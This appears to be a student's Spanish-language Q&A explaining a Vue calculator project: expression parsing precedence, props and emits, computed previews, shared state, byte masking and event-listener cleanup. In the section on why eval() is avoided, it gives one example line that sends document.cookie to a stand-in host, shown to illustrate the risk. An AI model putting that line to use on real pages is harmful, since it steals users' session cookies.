## 1. ¿En qué orden se llaman las funciones con `2+3*4`? ¿Por qué da 14 y no 20?
 
Primero tokenizar separa el texto en trozos: 2, +, 3, *, 4. Luego empieza expresion(), que es la de las sumas y llama a termino(), que es la de las multiplicaciones:
 
let valor = this.termino()
while (this.es('+') || this.es('-')) {
 
expresion coge el 2, ve el + y le pide a termino lo de la derecha. termino ve 3*4 y lo hace entero antes de devolverlo, así que devuelve 12. Al final se hace 2 + 12 = 14. No da 20 porque la multiplicación se hace antes que la suma.
 
## 2. ¿Por qué no se usa `eval()`?


Porque eval ejecuta cualquier código, no solo cuentas. Si alguien escribe algo malo, se ejecuta en la página. Por ejemplo:
 

eval("fetch('https://malo.com/?c=' + document.cookie)")

 
Esto mandaría las cookies del usuario a otra web. Mi analizador solo entiende números, operadores y unas funciones concretas. Si encuentra otra cosa, da error:
 

throw new Error(`Función desconocida: ${nombre}`)

 
## 3. ¿Qué recibe `BotonCalc` por props y qué emite?
 
defineProps({ etiqueta, tipo, desactivado })
defineEmits(['pulsar'])
 
Recibe el texto que se ve (etiqueta), el tipo (que decide el color) y si está desactivado. Cuando lo pulsas, solo avisa con pulsar. No cambia la expresión el mismo porque así el mismo botón sirve para todos los modos, y es otro el que decide qué hacer.
 
## 4. ¿Qué diferencia hay entre la vista previa y el resultado al pulsar `=`?
 
const vistaPrevia = computed(() => { ... evaluar(expresion.value ...) })

 
La vista previa es un computed: no se guarda, y Vue la vuelve a calcular sola cada vez que cambia la expresión. Si la expresión esta a medias (como 9÷), no muestra nada. El resultado de = sí se guarda en resultado y en ans y se añade al historial.
 
## 5. ¿Cómo consigues que la memoria y el historial sean iguales en todos los modos?
 
const valor = ref(0)   // fuera de la función
 
export function useMemoria() {
 
El ref está fuera de la función, así que solo se crea una vez y todos los componentes usan el mismo. Si estuviera dentro, cada uno tendría su propia memoria. El historial funciona igual.
 
## 6. En BYTE, ¿por qué 255 y −1 son lo mismo? ¿Qué hace la máscara?
 
255 en binario es 1111 1111. Si el primer bit es 1, el número se lee como negativo y se le resta 256: 255 − 256 = −1. Son los mismos bits, leídos de dos formas.
 
return valor & mascara(bits)

 
La máscara es 1111 1111 y se queda solo con los últimos 8 bits. Por ejemplo, si te pasas de 255, vuelve a empezar desde 0, como en un byte de verdad.
 
## 7. ¿Por qué hay que quitar el `keydown` en `onUnmounted`?
 
onMounted(() => window.addEventListener('keydown', alPulsarTecla))
onUnmounted(() => window.removeEventListener('keydown', alPulsarTecla))

 
Porque el evento está en window, y window no desaparece aunque se quite el componente. Si no lo quitas cada vez que el componente vuelve a aparecer se añade otro y al pulsar una tecla se escribiría dos o tres veces.